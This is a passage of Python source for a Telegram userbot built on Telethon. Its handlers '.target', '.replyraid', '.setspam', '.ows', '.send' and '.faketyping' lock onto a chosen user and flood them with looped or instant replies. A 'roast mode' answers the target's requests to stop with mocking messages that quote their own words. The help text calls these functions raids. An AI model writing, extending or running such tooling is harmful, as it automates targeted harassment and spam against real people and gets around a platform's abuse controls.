        uid = e.sender_id; u = await get_user(uid)
        if not u.get("session") and not u.get("is_host"): return await e.reply(fancy_box("LOGOUT", ["Not logged in"]), parse_mode="html")
        cl = host_clients.pop(uid, None)
        if cl:
            try: await cl.disconnect()
            except Exception: pass
        await set_field(uid, "session", ""); await set_field(uid, "is_host", 0)
        await e.reply(fancy_box("LOGGED OUT", ["Session cleared", "Use /host to login again"]), parse_mode="html")

# ═══════════════════════════════════════════════════════════════
#                    ⚙  USERBOT HANDLERS
# ═══════════════════════════════════════════════════════════════
def register_userbot_handlers(client, uid_owner):
    @client.on(events.NewMessage(incoming=True))
    async def _track_incoming(e):
        try:
            # 💥 REPLYRAID — 100% independent
            rr = REPLYRAID.get(uid_owner)
            if rr and e.sender_id == rr.get("user") and REPLYRAID_TEXTS:
                chat_match = (
                    e.chat_id == rr.get("chat")
                    or (hasattr(e.chat, "id") and e.chat.id == rr.get("chat"))
                )
                if chat_match:
                    try:
                        u = await get_user(uid_owner)
                        live_font = u.get("font", "small caps")
                    except Exception:
                        live_font = rr.get("font", "small caps")
                    rr_text = random.choice(REPLYRAID_TEXTS)
                    rr_text = apply_font(live_font, rr_text)
                    try:
                        await safe_send(client, e.chat_id, rr_text, reply_to=e.id)
                        log.warning(f"[replyraid] sent to {e.chat_id}")
                    except Exception as ex:
                        log.warning(f"[replyraid] send failed: {ex}")

            # 🛑 TARGET_TRACK logic
            info = TARGET_TRACK.get(uid_owner)
            if info and e.sender_id == info.get("user"):
                match = e.chat_id == info.get("chat") or (hasattr(e.chat, "id") and e.chat.id == info.get("chat"))
                if match:
                    info["last_msg"] = e.id
                    incoming_text = e.raw_text or ""

                    tloop = TARGET_LOOP.get(uid_owner)
                    if tloop:
                        tloop["last_incoming_text"] = incoming_text
                        if _is_pause_message(incoming_text):
                            tloop["pause_count"] = tloop.get("pause_count", 0) + 1
                            if tloop["pause_count"] >= PAUSE_TRIGGER_COUNT:
                                tloop["paused"] = True
                                tloop["paused_reply_text"] = incoming_text.strip()
                                log.warning("[target] PAUSED → roast mode")
                        elif _is_resume_message(incoming_text):
                            tloop["pause_count"] = 0
                            if tloop.get("paused"):
                                tloop["paused"] = False
                                tloop["last_incoming_text"] = ""
                                log.warning("[target] RESUME by full text")
                        else:
                            tloop["pause_count"] = 0

                    spam = RUNNING.get(uid_owner)
                    if spam and spam.get("kind") == "setspam":
                        spam["last_incoming_text"] = incoming_text
                        if _is_pause_message(incoming_text):
                            spam["pause_count"] = spam.get("pause_count", 0) + 1
                            if spam["pause_count"] >= PAUSE_TRIGGER_COUNT:
                                spam["paused"] = True
                                spam["paused_reply_text"] = incoming_text.strip()
                                log.warning("[spam] PAUSED → roast mode")
                        elif _is_resume_message(incoming_text):
                            spam["pause_count"] = 0
                            if spam.get("paused"):
                                spam["paused"] = False
                                spam["last_incoming_text"] = ""
                                log.warning("[spam] RESUME by full text")
                        else:
                            spam["pause_count"] = 0

            react = REACTORS.get(uid_owner)
            if react and react.get("mode") == "other" and e.sender_id == react.get("target"):
                match = react.get("chat") is None or e.chat_id == react.get("chat") or (hasattr(e.chat, "id") and e.chat.id == react.get("chat"))
                if match:
                    try: await client(SendReactionRequest(peer=e.chat_id, msg_id=e.id, reaction=[ReactionEmoji(emoticon=react["emoji"])]))
                    except Exception: pass
        except Exception as e:
            log.warning(f"[track_incoming] {e}")

    @client.on(events.MessageDeleted())
    async def _target_on_delete(e):
        try:
            info = TARGET_TRACK.get(uid_owner)
            if not info: return
            if info.get("last_msg") in e.deleted_ids:
                info["last_msg"] = None
            if info.get("original") in e.deleted_ids:
                info["original"] = None
        except Exception: pass

    @client.on(events.NewMessage(outgoing=True))
    async def _track_outgoing(e):
        try:
            if (e.raw_text or "").startswith((".", "/")): return
            react = REACTORS.get(uid_owner)
            if not react or react.get("mode") != "self": return
            target_chat = react.get("chat")
            if target_chat is not None:
                match = e.chat_id == target_chat or (hasattr(e.chat, "id") and e.chat.id == target_chat)
                if not match: return
            if e.id == react.get("ignore_id"): return
            try: await client(SendReactionRequest(peer=e.chat_id, msg_id=e.id, reaction=[ReactionEmoji(emoticon=react["emoji"])]))
            except Exception: pass
        except Exception: pass

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.ping(?:\s+(on|off))?$"))
    async def _ping(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1)
        u = await get_user(e.sender_id)
        if not u.get("ping_on", 1) and arg != "on":
            return
        if arg == "off":
            await set_field(e.sender_id, "ping_on", 0)
            return
        if arg == "on":
            await set_field(e.sender_id, "ping_on", 1)
            await e.respond(fancy_box("PING ON", ["Response enabled"], q="✅"), parse_mode="html")
            return
        await kill_cmd(e)
        t0 = time.time()
        m = await e.respond(small("ᴘɪɴɢɪɴɢ..."), parse_mode="html")
        await m.edit(fancy_box("PONG", [f"Speed: {round((time.time() - t0) * 1000, 2)}ms", "Status: Online 🟢"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.faketyping(?:\s+(-?\d+))?$"))
    async def _faketyping(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1); await kill_cmd(e)
        if not arg:
            return await e.respond(fancy_box("FAKETYPING", ["Usage: .faketyping <chat_id>"]), parse_mode="html")
        try:
            chat_id = int(arg)
            ent = await client.get_entity(chat_id)
        except Exception as ex:
            return await e.respond(fancy_box("ERROR", ["Invalid Chat ID", str(ex)[:30]]), parse_mode="html")

        if e.sender_id in FAKE_TYPING: FAKE_TYPING[e.sender_id].cancel()
        async def _task():
            try:
                while True:
                    async with client.action(ent, 'typing'): await asyncio.sleep(3)
            except asyncio.CancelledError: pass
            except Exception: pass
        FAKE_TYPING[e.sender_id] = asyncio.create_task(_task())
        await e.respond(fancy_box("FAKETYPING ON", [f"Chat ID: {chat_id}", "Status: Ghost Typing..."], q="Use .stopfaketyping to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.stopfaketyping$"))
    async def _stopfaketyping(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        task = FAKE_TYPING.pop(e.sender_id, None)
        if task:
            task.cancel()
            await e.respond(fancy_box("FAKETYPING OFF", ["Ghost typing stopped"]), parse_mode="html")
        else:
            await e.respond(fancy_box("FAKETYPING", ["No active ghost typing"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, chats="me", pattern=r"^\.help$"))
    async def _help(e):
        await kill_cmd(e)
        text = fancy_box("RURAL HELP", [
            ".ping — Bot latency",
            ".ping on/off — Toggle ping",
            ".info — User info (reply)",
            ".delay <s> — Set delay (0.3s+)",
            ".setfont — View fonts",
            ".setfont <n> — Set font",
            ".target <link> <name> — Inline text loop",
            ".replyraid <link> — Instant reply loop",
            ".at <l> — Lock target",
            ".atrepeat <n> — Repeat letters",
            ".ows <l> <t> — Word loop",
            ".sows — Stop ows",
            ".setspam <l> — Spam loop",
            ".send <n> <d> <t> — Send n times",
            ".setsuffix <t> — Set suffix",
            ".atsuffix <t> — Set suffix for .at",
            ".setprefix a, b — Set prefix",
            ".stopat — Stop at raid (NOT .target)",
            ".stopall — Stop all (including .target/.replyraid)",
            ".faketyping <id> — Ghost typing",
            ".stopfaketyping — Stop ghost typing",
            ".ar <e> — Auto react",
            ".mute/gcmute — Mute user",
            "/host — Login session",
            "/admin — Admin Panel"
        ], q="Your complete command guide", pre=True)
        await e.respond(text, parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.info$"))
    async def _info(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        if not e.is_reply:
            await kill_cmd(e)
            return await e.respond(fancy_box("INFO", ["Reply to a user's message"]), parse_mode="html")
        r = await e.get_reply_message()
        u = await r.get_sender()
        await kill_cmd(e)
        await e.respond(fancy_box("USER INFO", [f"ID: {u.id}", f"Name: {esc(u.first_name or '—')}", f"Username: @{u.username}" if u.username else "Username: —"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.delay(?:\s+(\d+(?:\.\d+)?))?$"))
    async def _delay(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        g = e.pattern_match.group(1); await kill_cmd(e)
        if not g:
            u = await get_user(e.sender_id)
            return await e.respond(fancy_box("DELAY", [f"Current: {fmt_delay(u['delay'])}"]), parse_mode="html")
        sec = max(MIN_DELAY, float(g))
        await set_field(e.sender_id, "delay", sec)
        st = TARGET_LOOP.get(e.sender_id)
        if st: st["delay"] = sec
        await e.respond(fancy_box("DELAY SET", [f"New: {fmt_delay(sec)}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setfont(?:\s+(.+))?$"))
    async def _setfont(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        u, arg = await get_user(e.sender_id), e.pattern_match.group(1); await kill_cmd(e)
        if not arg:
            lines = [f"{'✅' if k == u['font'] else '▫️'} {k} → {apply_font(k, 'Rural')}" for k in FONT_KEYS]
            return await e.respond(fancy_box("FONT CHOOSER", [f"Current: {u['font']}"] + lines, q="Use .setfont <name>"), parse_mode="html")
        name = arg.strip().lower()
        if name not in FONTS:
            return await e.respond(fancy_box("UNKNOWN", [f"Check: {', '.join(FONT_KEYS)}"]), parse_mode="html")
        await set_field(e.sender_id, "font", name)
        st = TARGET_LOOP.get(e.sender_id)
        if st: st["font"] = name
        await e.respond(fancy_box("FONT SET", [f"Font: {name}", f"Preview: {apply_font(name, 'Rural')}"], q="Applied to .target too"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.target(?:\s+(.+))?$"))
    async def _target_cmd(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1)
        await kill_cmd(e)
        if not arg:
            return await e.respond(fancy_box("TARGET", [
                "Usage: .target <link> <name>",
                "Examples:",
                "  .target https://t.me/user/123 Roshan",
                "  .target https://t.me/c/123456/789 Roshan",
                "  .target @user 123 Roshan",
            ], q="Inline texts loop"), parse_mode="html")
        chat_id = msg_id = manual_name = None
        m = re.match(r'(?:https?://)?t\.me/(?:c/)?([^/\s]+)/(\d+)\s*(.*)$', arg)
        if m:
            raw_chat, msg_id = m.group(1), int(m.group(2))
            chat_id = int(f"-100{raw_chat}") if raw_chat.isdigit() else raw_chat
            manual_name = m.group(3).strip() or None
        else:
            m2 = re.match(r'(\S+)\s+(\d+)\s*(.*)$', arg)
            if m2:
                chat_id, msg_id = m2.group(1), int(m2.group(2))
                manual_name = m2.group(3).strip() or None
        if not chat_id or not msg_id:
            return await e.respond(fancy_box("TARGET", ["Invalid format", "Use: .target t.me/user/123 Name"], q="❌"), parse_mode="html")
        try:
            ent = await client.get_entity(chat_id)
            peer_val = await _resolve_val(client.get_peer_id(ent))
            peer_id = _safe_int(peer_val) if _safe_int(peer_val) is not None else peer_val
            msg = await client.get_messages(ent, ids=msg_id)
            if not msg:
                return await e.respond(fancy_box("TARGET", [f"Msg {msg_id} not found"], q="❌"), parse_mode="html")
            sender = await msg.get_sender()
            sid = _safe_int(await _resolve_val(getattr(sender, "id", None)))
            if sid is None:
                return await e.respond(fancy_box("TARGET", ["Cannot resolve sender"], q="❌"), parse_mode="html")
            u = await get_user(e.sender_id)
            old = TARGET_LOOP.pop(e.sender_id, None)
            if old: old["stop"]["stop"] = True
            stop = {"stop": False}
            TARGET_LOOP[e.sender_id] = {
                "chat": peer_id,
                "user": sid,
                "name": manual_name or getattr(sender, "first_name", None) or getattr(sender, "username", None) or "there",
                "anchor": msg_id,
                "anchor_version": 1,
                "sequence": _make_sequence(),
                "index": 0,
                "last_tail": None,
                "delay": float(u.get("delay", 1) or 1),
                "font": u.get("font", "small caps"),
                "stop": stop,
                "paused": False,
                "pause_count": 0,
                "last_incoming_text": "",
                "paused_reply_text": "",
            }
            TARGET_TRACK[e.sender_id] = {"chat": peer_id, "user": sid, "last_msg": msg_id, "original": msg_id}
            asyncio.create_task(_target_sender_loop(client, e.sender_id))
            await e.respond(fancy_box("TARGET LOCKED", [
                f"Name: {esc(TARGET_LOOP[e.sender_id]['name'])}",
                f"User: {sid}",
                f"Chat: {peer_id}",
                f"Anchor: {msg_id}",
                f"Texts: {len(SAVED_TEXTS)}",
                f"Font: {TARGET_LOOP[e.sender_id]['font']}",
                f"Delay: {fmt_delay(TARGET_LOOP[e.sender_id]['delay'])}",
            ], q="Random sequence · pause → roast mode"), parse_mode="html")
        except Exception as ex:
            await e.respond(fancy_box("TARGET FAIL", [esc(str(ex)[:80])], q="❌"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.replyraid(?:\s+(.+))?$"))
    async def _replyraid(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        link = e.pattern_match.group(1); await kill_cmd(e)
        if not link:
            return await e.respond(fancy_box("REPLYRAID", ["Usage: .replyraid <link>"], q="⚡"), parse_mode="html")
        chat, msg = parse_link(link)
        if not chat:
            return await e.respond(fancy_box("REPLYRAID", ["Invalid link"], q="❌"), parse_mode="html")
        try: me_id = (await client.get_me()).id
        except Exception:
            return await e.respond(fancy_box("ERROR", ["No own ID"]), parse_mode="html")
        resolved_chat, target_user = await resolve_target(client, chat, msg, me_id)
        if target_user is None:
            return await e.respond(fancy_box("REPLYRAID", ["Target not found"], q="❌"), parse_mode="html")

        u = await get_user(e.sender_id)
        REPLYRAID[e.sender_id] = {
            "chat": resolved_chat,
            "user": target_user,
            "font": u.get("font", "small caps"),
        }
        TARGET_TRACK[e.sender_id] = {
            "chat": resolved_chat,
            "user": target_user,
            "last_msg": msg,
            "original": msg,
        }
        await e.respond(fancy_box("REPLYRAID ON", [
            f"Chat: {resolved_chat}",
            f"Target: {target_user}",
            f"Texts: {len(REPLYRAID_TEXTS)}",
            f"Font: {u.get('font', 'small caps')}",
        ], q="⚡ Instant reply"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.at(?:\s+(.+))?$"))
    async def _at(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        link = e.pattern_match.group(1); await kill_cmd(e)
        if not link:
            return await e.respond(fancy_box("AT", ["Usage: .at <link>"]), parse_mode="html")
        chat, msg = parse_link(link)
        if not chat:
            return await e.respond(fancy_box("AT", ["Invalid link"]), parse_mode="html")
        try: me_id = (await client.get_me()).id
        except Exception:
            return await e.respond(fancy_box("ERROR", ["No own ID"]), parse_mode="html")
        resolved_chat, target_user = await resolve_target(client, chat, msg, me_id)
        if target_user is None:
            return await e.respond(fancy_box("TARGET NOT FOUND", ["Could not identify target"], q="Use valid link"), parse_mode="html")
        await set_target(e.sender_id, str(resolved_chat), msg)
        ACTIVE_AT[e.sender_id] = {"chat": resolved_chat, "msg": msg}
        TARGET_TRACK[e.sender_id] = {"chat": resolved_chat, "user": target_user, "last_msg": msg, "original": msg}
        await e.respond(fancy_box("TARGET LOCKED", [f"Chat: {resolved_chat}", f"Target: {target_user}", f"Msg: {msg}"], q="Dynamic replies"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.atrepeat(?:\s+(\d+))?$"))
    async def _atrepeat(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        g = e.pattern_match.group(1); await kill_cmd(e)
        if not g:
            u = await get_user(e.sender_id)
            return await e.respond(fancy_box("ATREPEAT", [f"Current: {u.get('atrepeat', 1)}x"]), parse_mode="html")
        n = max(1, min(int(g), 20))
        await set_field(e.sender_id, "atrepeat", n)
        await e.respond(fancy_box("ATREPEAT SET", [f"Repeat: {n}x", f"Example: hi → {''.join(c * n for c in 'hi')}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, chats="me"))
    async def _saved(e):
        txt = e.raw_text or ""
        if not txt or txt.startswith(".") or txt.startswith("/"): return
        if not await is_allowed(e.sender_id): return
        info = ACTIVE_AT.get(e.sender_id)
        if not info: return
        u = await get_user(e.sender_id)
        n = u.get("atrepeat", 1) or 1
        if n > 1: txt = "".join(c * n for c in txt)
        atsuffix = u.get("atsuffix", "")
        if atsuffix:
            txt = f"{atsuffix} {txt}"
        styled = apply_font(u["font"], txt)
        reply_id = await get_best_reply_id(e.sender_id, client)
        await safe_send(client, info["chat"], styled, reply_to=reply_id)
        d = float(u["delay"] or 1)
        if d > 0: await asyncio.sleep(max(d, MIN_DELAY))

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.stopat$"))
    async def _stopat(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        ACTIVE_AT.pop(e.sender_id, None)
        TARGET_TRACK.pop(e.sender_id, None)
        REACTORS.pop(e.sender_id, None)
        r = RUNNING.pop(e.sender_id, None)
        if r: r["stop"]["stop"] = True
        await clear_target(e.sender_id); await kill_cmd(e)
        await e.respond(fancy_box("STOPPED", ["At raid", "Auto react"], q=".target still running — use .stopall"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.stopall$"))
    async def _stopall(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        for uid, r in list(RUNNING.items()):
            if isinstance(r, dict) and "stop" in r:
                r["stop"]["stop"] = True
        for st in TARGET_LOOP.values():
            if isinstance(st, dict) and "stop" in st:
                st["stop"]["stop"] = True
        TARGET_LOOP.clear()
        REPLYRAID.clear()
        for tasks in [ACTIVE_AT, TARGET_TRACK, REACTORS]: tasks.clear()
        RUNNING.clear()
        for t in FAKE_TYPING.values(): t.cancel()
        FAKE_TYPING.clear()
        async with _db_lock:
            await _db.execute("DELETE FROM targets")
            await _db.commit()
        await e.respond(fancy_box("STOPALL", ["Raids · Target · ReplyRaid · Ghost Typing · Spam Halted"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.sows$"))
    async def _sows(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        r = RUNNING.get(e.sender_id)
        if r and r.get("kind") == "ows":
            r["stop"]["stop"] = True; RUNNING.pop(e.sender_id, None)
            await e.respond(fancy_box("OWS STOPPED", ["Loop halt"]), parse_mode="html")
        else:
            await e.respond(fancy_box("SOWS", ["No active loop"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.ar(?:\s+(.+))?$"))
    async def _ar(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1); await kill_cmd(e)
        if not arg:
            return await e.respond(fancy_box("AR", ["Usage: .ar <emoji>"], q="Reply = that user | Normal = your own"), parse_mode="html")
        emoji = arg.strip()
        if e.is_reply:
            r = await e.get_reply_message(); s = await r.get_sender()
            m = await e.respond(fancy_box("AUTO REACT", [f"Target: {esc(s.first_name or '—')}", f"Emoji: {emoji}"], q=".sar to stop"), parse_mode="html")
            REACTORS[e.sender_id] = {"mode": "other", "target": s.id, "emoji": emoji, "chat": e.chat_id, "ignore_id": m.id}
        else:
            m = await e.respond(fancy_box("AUTO REACT", ["Mode: My msgs", f"Emoji: {emoji}"], q=".sar to stop"), parse_mode="html")
            REACTORS[e.sender_id] = {"mode": "self", "target": e.sender_id, "emoji": emoji, "chat": e.chat_id, "ignore_id": m.id}

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.sar$"))
    async def _sar(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await kill_cmd(e)
        if e.sender_id in REACTORS:
            REACTORS.pop(e.sender_id, None)
            await e.respond(fancy_box("REACT STOPPED", ["Halt"]), parse_mode="html")
        else:
            await e.respond(fancy_box("SAR", ["No active reactor"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.ows(?:\s+(.+))?$"))
    async def _ows(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        raw = e.pattern_match.group(1); await kill_cmd(e)
        if not raw or " " not in raw:
            return await e.respond(fancy_box("OWS", ["Usage: .ows <link> <text>"]), parse_mode="html")
        link, text = raw.split(" ", 1)
        chat, msg = parse_link(link)
        if not chat:
            return await e.respond(fancy_box("OWS", ["Invalid link"]), parse_mode="html")
        try: me_id = (await client.get_me()).id
        except Exception:
            return await e.respond(fancy_box("ERROR", ["No own ID"]), parse_mode="html")
        chat, target_user = await resolve_target(client, chat, msg, me_id)
        if target_user is None:
            return await e.respond(fancy_box("TARGET NOT FOUND", ["Cannot identify"], q="Try valid link"), parse_mode="html")
        TARGET_TRACK[e.sender_id] = {"chat": chat, "user": target_user, "last_msg": msg, "original": msg}
        u = await get_user(e.sender_id)
        words = [apply_font(u["font"], w) for w in text.split()]
        stop = {"stop": False}; RUNNING[e.sender_id] = {"stop": stop, "kind": "ows"}
        d = max(float(u["delay"] or 1), MIN_DELAY)
        async def _run():
            none_streak = 0
            while not stop["stop"]:
                for w in words:
                    if stop["stop"]: break
                    rid = await get_best_reply_id(e.sender_id, client)
                    if rid is None:
                        none_streak += 1
                        if none_streak >= 10: RUNNING.pop(e.sender_id, None); return
                        await asyncio.sleep(d); continue
                    none_streak = 0
                    await safe_send(client, chat, w, reply_to=rid)
                    await asyncio.sleep(d)
            RUNNING.pop(e.sender_id, None)
        asyncio.create_task(_run())
        await e.respond(fancy_box("OWS STARTED", [f"Words: {len(words)}", f"Target: {target_user}", f"Delay: {fmt_delay(d)}"], q=".sows to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.clearest$"))
    async def _clearest(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        await clear_all(e.sender_id); await kill_cmd(e)
        await e.respond(fancy_box("CLEARED", ["Suffix", "Prefix", "Atsuffix", "Font", "Delay", "Atrepeat"], q="All reset"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setsuffix(?:\s+(.+))?$"))
    async def _setsuffix(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        txt = e.pattern_match.group(1); await kill_cmd(e)
        if not txt:
            return await e.respond(fancy_box("SETSUFFIX", ["Usage: .setsuffix <text>"]), parse_mode="html")
        await set_field(e.sender_id, "suffix", txt.strip())
        await e.respond(fancy_box("SUFFIX SAVED", [f"Text: {esc(txt.strip())}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.atsuffix(?:\s+(.+))?$"))
    async def _atsuffix(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        txt = e.pattern_match.group(1); await kill_cmd(e)
        if not txt:
            return await e.respond(fancy_box("ATSUFFIX", ["Usage: .atsuffix <text>"]), parse_mode="html")
        await set_field(e.sender_id, "atsuffix", txt.strip())
        await e.respond(fancy_box("AT-SUFFIX SAVED", [f"Text: {esc(txt.strip())}"], q="Use with .at"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setprefix(?:\s+(.+))?$"))
    async def _setprefix(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        raw = e.pattern_match.group(1); await kill_cmd(e)
        if not raw:
            return await e.respond(fancy_box("SETPREFIX", ["Usage: .setprefix a, b"]), parse_mode="html")
        items = [x.strip() for x in raw.split(",") if x.strip()]
        await set_field(e.sender_id, "prefix", "||".join(items))
        await e.respond(fancy_box("PREFIX SAVED", [f"Count: {len(items)}", f"Text: {' · '.join(esc(i) for i in items)}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.setspam(?:\s+(.+))?$"))
    async def _setspam(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        link = e.pattern_match.group(1); await kill_cmd(e)
        if not link:
            return await e.respond(fancy_box("SETSPAM", ["Usage: .setspam <link>"]), parse_mode="html")
        chat, msg = parse_link(link)
        if not chat:
            return await e.respond(fancy_box("SETSPAM", ["Invalid link"]), parse_mode="html")
        try: me_id = (await client.get_me()).id
        except Exception:
            return await e.respond(fancy_box("ERROR", ["No own ID"]), parse_mode="html")
        chat, target_user = await resolve_target(client, chat, msg, me_id)
        if target_user is None:
            return await e.respond(fancy_box("TARGET NOT FOUND", ["Cannot identify"], q="Try valid link"), parse_mode="html")
        TARGET_TRACK[e.sender_id] = {"chat": chat, "user": target_user, "last_msg": msg, "original": msg}
        u = await get_user(e.sender_id)
        suffix = u["suffix"]; prefixes = [p for p in u["prefix"].split("||") if p]
        if not prefixes and not suffix:
            return await e.respond(fancy_box("SETSPAM", ["Set .setsuffix / .setprefix first"]), parse_mode="html")
        r_old = RUNNING.pop(e.sender_id, None)
        if r_old and isinstance(r_old, dict) and "stop" in r_old:
            r_old["stop"]["stop"] = True
        stop = {"stop": False}
        RUNNING[e.sender_id] = {
            "stop": stop, "kind": "setspam",
            "paused": False,
            "pause_count": 0,
            "last_incoming_text": "",
            "paused_reply_text": "",
        }
        d = max(float(u["delay"] or 1), MIN_DELAY)
        async def _loop():
            typing_task = asyncio.create_task(_typing_loop_for_chat(client, chat, stop))
            try:
                while not stop["stop"]:
                    spam_state = RUNNING.get(e.sender_id, {})
                    if spam_state.get("paused"):
                        rid = await get_best_reply_id(e.sender_id, client)
                        if rid is not None:
                            roast = random.choice(ROAST_TEXTS)
                            wo = spam_state.get("paused_reply_text", "")
                            text = roast.replace("(jo bheja wo)", wo)
                            text = apply_font(u["font"], text)
                            try:
                                await safe_send(client, chat, text, reply_to=rid)
                            except Exception as ex:
                                log.warning(f"[spam-roast] {ex}")
                        await asyncio.sleep(d)
                        continue
                    for p in prefixes:
                        if stop["stop"]: break
                        spam_state = RUNNING.get(e.sender_id, {})
                        if spam_state.get("paused"): break
                        combined = f"{suffix} {p}".strip()
                        rid = await get_best_reply_id(e.sender_id, client)
                        if rid is None:
                            await asyncio.sleep(d)
                            continue
                        await safe_send(client, chat, apply_font(u["font"], combined), reply_to=rid)
                        await asyncio.sleep(d)
            finally:
                try: typing_task.cancel()
                except Exception: pass
            RUNNING.pop(e.sender_id, None)
        asyncio.create_task(_loop())
        await e.respond(fancy_box("SPAM STARTED", [f"Suffix: {esc(suffix or '—')}", f"Prefix: {len(prefixes)}", f"Target: {target_user}", f"Delay: {fmt_delay(d)}"], q=".stopall to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.send\s+(\d+)\s+(\d+(?:\.\d+)?)\s+(.+)$"))
    async def _send(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        times = min(int(e.pattern_match.group(1)), 100); delay = max(MIN_DELAY, float(e.pattern_match.group(2)))
        text = e.pattern_match.group(3); u = await get_user(e.sender_id)
        styled = apply_font(u["font"], text); reply_to = None
        if e.is_reply: reply_to = (await e.get_reply_message()).id
        chat = e.chat_id; await kill_cmd(e)
        stop = {"stop": False}; RUNNING[e.sender_id] = {"stop": stop, "kind": "send"}
        async def _run():
            for _ in range(times):
                if stop["stop"]: break
                await safe_send(client, chat, styled, reply_to=reply_to)
                await asyncio.sleep(delay)
            RUNNING.pop(e.sender_id, None)
        asyncio.create_task(_run())
        await e.respond(fancy_box("SEND STARTED", [f"Times: {times}", f"Delay: {fmt_delay(delay)}", f"Text: {esc(text[:25])}{'…' if len(text) > 25 else ''}"], q=".stopall to stop"), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.invite(?:\s+(.+))?$"))
    async def _invite(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        arg = e.pattern_match.group(1); await kill_cmd(e)
        if not e.is_group:
            return await e.respond(fancy_box("INVITE", ["Only in groups"]), parse_mode="html")
        if not arg:
            return await e.respond(fancy_box("INVITE", ["Usage: .invite @user"]), parse_mode="html")
        uname = arg.strip().lstrip("@")
        try: target = await client.get_entity(uname)
        except Exception:
            return await e.respond(fancy_box("INVITE", ["User not found"]), parse_mode="html")
        try:
            await client(InviteToChannelRequest(e.chat_id, [target]))
            await e.respond(fancy_box("INVITED", [esc(target.first_name or "—")]), parse_mode="html")
        except Exception as ex:
            await e.respond(fancy_box("INVITE FAIL", [f"Error: {esc(str(ex)[:80])}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.(mute|unmute)(?:\s+(.+))?$"))
    async def _mute(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        act, arg = e.pattern_match.group(1), e.pattern_match.group(2); await kill_cmd(e)
        target_id, name = None, "—"
        if e.is_reply:
            s = await (await e.get_reply_message()).get_sender(); target_id, name = s.id, s.first_name
        elif arg:
            try:
                ent = await client.get_entity(arg.strip().lstrip("@")); target_id, name = ent.id, ent.first_name
            except Exception:
                return await e.respond(fancy_box("MUTE", ["User not found"]), parse_mode="html")
        if not target_id:
            return await e.respond(fancy_box("MUTE", ["Reply or @user"]), parse_mode="html")
        if act == "mute":
            await add_mute(e.sender_id, target_id, "dm", 0)
            await e.respond(fancy_box("DM MUTED", [f"User: {esc(name)}"]), parse_mode="html")
        else:
            await remove_mute(e.sender_id, target_id, "dm", 0)
            await e.respond(fancy_box("DM UNMUTED", [f"User: {esc(name)}"]), parse_mode="html")

    @client.on(events.NewMessage(outgoing=True, pattern=r"^\.(gcmute|gcunmute)(?:\s+(.+))?$"))
    async def _gcmute(e):
        if not await is_allowed(e.sender_id): return await denied_msg(e)
        act, arg = e.pattern_match.group(1), e.pattern_match.group(2); await kill_cmd(e)
        if not e.is_group:
            return await e.respond(fancy_box("GCMUTE", ["Only in GC"]), parse_mode="html")
        target_id, name = None, "—"
        if e.is_reply:
            s = await (await e.get_reply_message()).get_sender(); target_id, name = s.id, s.first_name
        elif arg:
            try:
                ent = await client.get_entity(arg.strip().lstrip("@")); target_id, name = ent.id, ent.first_name
            except Exception:
                return await e.respond(fancy_box("GCMUTE", ["User not found"]), parse_mode="html")
        if not target_id:
            return await e.respond(fancy_box("GCMUTE", ["Reply or @user"]), parse_mode="html")
        if act == "gcmute":
            await add_mute(e.sender_id, target_id, "gc", e.chat_id)
